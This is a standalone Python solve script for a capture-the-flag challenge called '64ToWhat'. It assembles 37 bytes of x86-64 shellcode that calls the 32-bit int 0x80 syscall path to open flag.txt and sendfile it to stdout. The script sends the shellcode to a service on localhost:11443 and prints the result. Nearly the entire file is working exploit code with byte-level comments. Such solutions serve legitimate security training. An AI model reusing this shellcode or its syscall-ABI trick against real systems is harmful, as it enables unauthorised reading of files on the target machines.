#!/usr/bin/env python3
"""
64ToWhat - standalone local exploit.

Usage:  python3 local_solve.py   (instance must be running on localhost:11443)

What it does:
  1. Sends 37 bytes of shellcode that use the 32-bit compatibility syscall path
     (int 0x80) with i386 syscall numbers:
        open("flag.txt", 0)           -> i386 nr 5
        sendfile(1, fd, NULL, 0x1000) -> i386 nr 187
  2. The flag is written to stdout by sendfile and read back.

The bytes are exactly the assembled solution/sc.s. Use `mov al, 187` (not
`push 187; pop rax`): after open() the upper bytes of eax are already zero
(fd is small), so mov al yields eax == 187. A `push 187` sign-extends 0xbb to
0xffffffbb, which is not a valid i386 syscall number and the process dies.
"""
import socket
import struct

HOST = "localhost"
PORT = 11443

CODE = 0x40404000  # fixed address the challenge mmaps our shellcode at

# --- build the shellcode ---------------------------------------------------
# Byte-for-byte identical to assembling solution/sc.s with:
#   as --64 -o sc.o sc.s && objcopy -O binary -j .text sc.o sc.bin
prefix_len = 5 + 2 + 2 + 1 + 1 + 2 + 2 + 2 + 1 + 5 + 2 + 2 + 1  # = 28 bytes
addr = CODE + prefix_len  # 0x4040401c -> address of the inline "flag.txt"
shellcode = (
    b"\xbb" + struct.pack("<I", addr) +   # mov ebx, addr        (5)
    b"\x31\xc9" +                         # xor ecx, ecx         (2)
    b"\x6a\x05" +                         # push 5               (2)
    b"\x58" +                             # pop rax              (1)
    b"\x99" +                             # cdq                  (1)
    b"\xcd\x80" +                         # int 0x80  (open)     (2)
    b"\x89\xc1" +                         # mov ecx, eax         (2)
    b"\x6a\x01" +                         # push 1               (2)
    b"\x5b" +                             # pop rbx              (1)
    b"\xbe\x00\x10\x00\x00" +             # mov esi, 0x1000      (5)
    b"\xb0\xbb" +                         # mov al, 187          (2)
    b"\xcd\x80" +                         # int 0x80  (sendfile) (2)
    b"\xc3" +                             # ret                  (1)
    b"flag.txt\x00"                       # string               (9)
)
assert len(shellcode) <= 0x28, len(shellcode)
assert shellcode.hex() == "bb1c40404031c96a055899cd8089c16a015bbe00100000b0bbcd80c3666c61672e74787400"
print(f"[*] shellcode length = {len(shellcode)} bytes")

# --- connect ---------------------------------------------------------------
s = socket.create_connection((HOST, PORT), timeout=10)
s.settimeout(5)

banner = b""
while b"Shellcode: " not in banner:
    chunk = s.recv(4096)
    if not chunk:
        break
    banner += chunk

s.sendall(shellcode)

out = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        out += chunk
except socket.timeout:
    pass
s.close()

print(out.decode("utf-8", "replace"))
